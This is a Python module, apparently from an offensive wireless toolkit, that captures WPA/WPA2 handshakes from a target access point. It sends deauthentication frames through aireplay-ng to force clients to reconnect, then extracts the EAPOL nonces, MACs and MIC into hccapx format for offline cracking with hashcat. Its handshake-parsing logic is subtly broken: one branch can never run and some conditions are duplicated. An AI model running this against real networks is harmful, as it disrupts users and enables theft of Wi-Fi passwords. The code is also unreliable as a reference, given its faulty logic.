"""
WPA/WPA2 handshake capture and extraction.
Parses 4-way handshake from pcap, verifies completeness,
outputs hccapx format for hashcat.
"""
import os
import time
import struct
from typing import Optional

from core.adapter import create_io, PacketIO
from core.native import has_tool, airodump_scan, aireplay_deauth, hcxdumptool_capture
from utils.crypto import format_hccapx


def extract_handshake(pcap_path: str) -> Optional[dict]:
    """Extract WPA 4-way handshake data from a pcap file.
    Returns dict with ANonce, SNonce, AP_MAC, STA_MAC, EAPOL payload, MIC,
    or None if no complete handshake found.
    """
    from utils.pcap import extract_eapol_frames
    eapol_frames = extract_eapol_frames(pcap_path)
    if len(eapol_frames) < 2:
        return None

    # Reconstruct handshake: find EAPOL M1-M4 pairs
    # M1: AP -> STA (has ANonce)
    # M2: STA -> AP (has SNonce + MIC)
    # M3: AP -> STA (has ANonce + MIC)
    # M4: STA -> AP (has MIC)

    m1 = m2 = m3 = m4 = None
    for src, dst, raw in eapol_frames:
        if len(raw) < 100:
            continue
        # Find EAPOL header (after radiotap + 802.11 + LLC)
        eapol_off = _find_eapol_offset(raw)
        if eapol_off < 0:
            continue

        eapol_type = raw[eapol_off + 1]  # 0=1=EAPOL-Key
        key_info = struct.unpack_from(">H", raw, eapol_off + 5)[0]

        key_type = key_info & 0x0007
        is_pairwise = (key_info >> 3) & 0x01
        mic_bit = (key_info >> 8) & 0x01

        if key_type == 2 and is_pairwise:  # Pairwise key
            key_data_len = struct.unpack_from(">H", raw, eapol_off + 21)[0]
            key_offset = eapol_off + 1 + 4 + 1 + 3 + 2 + 8 + 32 + 16 + 8 + 8 + 16 + 16

            if key_data_len == 0 and not mic_bit:
                m1 = raw
            elif mic_bit and key_data_len > 0 and not m1:
                # Could be M2 or M3
                if m1 and not m2:
                    m2 = raw
                elif m2 and not m3:
                    m3 = raw
                elif m3 and not m4:
                    m4 = raw

    # We need at least M1+M2, or M2+M3 for a usable handshake
    if not (m1 and m2) and not (m2 and m3):
        return None

    # Extract nonces from M1 and M2
    eapol_off_1 = _find_eapol_offset(m1 or m2)
    eapol_off_2 = _find_eapol_offset(m2 or m1)

    anonce = (m1 or m3)[eapol_off_1 + 17:eapol_off_1 + 49] if m1 else b""
    snonce = (m2 or m2)[eapol_off_2 + 17:eapol_off_2 + 49] if m2 else b""

    if len(anonce) != 32 or len(snonce) != 32:
        return None

    # Extract MACs from frame headers
    ap_mac = _extract_mac(m2 or m1, 1)  # addr1 = receiver = AP for M2
    sta_mac = _extract_mac(m2 or m1, 2)  # addr2 = sender = STA for M2

    # EAPOL payload for MIC verification
    eapol_payload = m2 or m1
    eapol_start = _find_eapol_offset(eapol_payload)
    eapol_frame = eapol_payload[eapol_start:]

    # MIC is at bytes 81-97 of EAPOL frame
    mic = eapol_frame[81:97] if len(eapol_frame) > 97 else b""

    return {
        "anonce": anonce,
        "snonce": snonce,
        "ap_mac": ap_mac,
        "sta_mac": sta_mac,
        "eapol_frame": eapol_frame,
        "mic": mic,
    }


def capture_handshake(iface: str, bssid: str, channel: int = 0,
                      essid: str = "", duration: int = 120,
                      deauth_count: int = 3) -> Optional[str]:
    """Capture a WPA handshake for a specific AP.
    If clients exist, deauth them to force re-auth.
    Returns hccapx hash line or None.
    """
    if not bssid:
        raise ValueError("Target BSSID must be explicitly specified")

    prefix = f"/tmp/handshake-{bssid.replace(':', '-')}-{int(time.time())}"

    # Start capture
    if has_tool("airodump-ng"):
        # We do capture + deauth in parallel (start capture, wait, deauth, wait)
        import threading, subprocess

        # Start airodump in background to capture
        cap_cmd = ["airodump-ng", iface, "--bssid", bssid,
                    "-w", prefix, "--output-format", "pcap"]
        if channel:
            cap_cmd += ["-c", str(channel)]

        proc = subprocess.Popen(cap_cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

        # Wait a few seconds then send deauth
        time.sleep(5)
        if has_tool("aireplay-ng"):
            aireplay_deauth(deauth_count, bssid, iface=iface)

        # Wait for handshake capture
        time.sleep(max(10, duration - 5))

        proc.terminate()
        try:
            proc.wait(timeout=5)
        except subprocess.TimeoutExpired:
            proc.kill()

        # Check for pcap
        pcap_path = prefix + "-01.cap"
        if not os.path.exists(pcap_path):
            pcap_path = prefix + "-01.pcap"

        if os.path.exists(pcap_path):
            return _handshake_to_hccapx(pcap_path, essid)
    else:
        # Fallback: use hcxdumptool if available
        if has_tool("hcxdumptool"):
            out = prefix + ".pcapng"
            hcxdumptool_capture(iface, channel=str(channel) if channel else "",
                               bssid=bssid, timeout=duration, outfile=out)
            if os.path.exists(out):
                return _handshake_to_hccapx(out, essid)

    return None


def _handshake_to_hccapx(pcap_path: str, essid: str = "") -> Optional[str]:
    """Extract handshake from pcap and format as hccapx."""
    hs = extract_handshake(pcap_path)
    if not hs:
        return None
    return format_hccapx(
        essid=essid,
        ap_mac=hs["ap_mac"],
        sta_mac=hs["sta_mac"],
        anonce=hs["anonce"],
        snonce=hs["snonce"],
        eapol_frame=hs["eapol_frame"]
    )


def _find_eapol_offset(data: bytes) -> int:
    """Find EAPOL header within raw frame."""
    # Skip radiotap
    offset = 0
    if len(data) > 4 and data[0] == 0x00:
        rt_len = struct.unpack_from("<H", data, 2)[0]
        offset = rt_len

    # Skip 802.11 header
    fc = struct.unpack_from("<H", data, offset)[0]
    frame_type = (fc >> 2) & 0x03
    if frame_type == 2:  # Data
        hdr_len = 24
        to_ds = (fc >> 8) & 0x01
        from_ds = (fc >> 9) & 0x01
        if to_ds and from_ds:
            hdr_len = 30
        offset += hdr_len

    # Skip LLC (8 bytes if SNAP)
    if offset + 8 < len(data):
        if data[offset:offset + 3] == b"\xAA\xAA\x03" or data[offset:offset + 3] == b"\xAA\xAA\x03":
            offset += 8

    # Should now be at EAPOL
    if offset + 4 < len(data) and data[offset:offset + 4] == b"\x88\x8E\x01\x03":
        return offset + 2  # skip EAPOL ethertype, point to version/type

    # Search
    for i in range(max(0, offset - 8), min(len(data) - 10, offset + 100)):
        if data[i:i + 4] == b"\x88\x8E\x01\x03":
            return i + 2

    return -1


def _extract_mac(data: bytes, addr_idx: int) -> str:
    """Extract MAC address from 802.11 header by index (1=addr1, 2=addr2, 3=addr3)."""
    offset = 0
    if len(data) > 4 and data[0] == 0x00:
        offset = struct.unpack_from("<H", data, 2)[0]
    mac_start = offset + 4 + (addr_idx - 1) * 6
    if mac_start + 6 <= len(data):
        return ":".join(f"{b:02x}" for b in data[mac_start:mac_start + 6])
    return ""
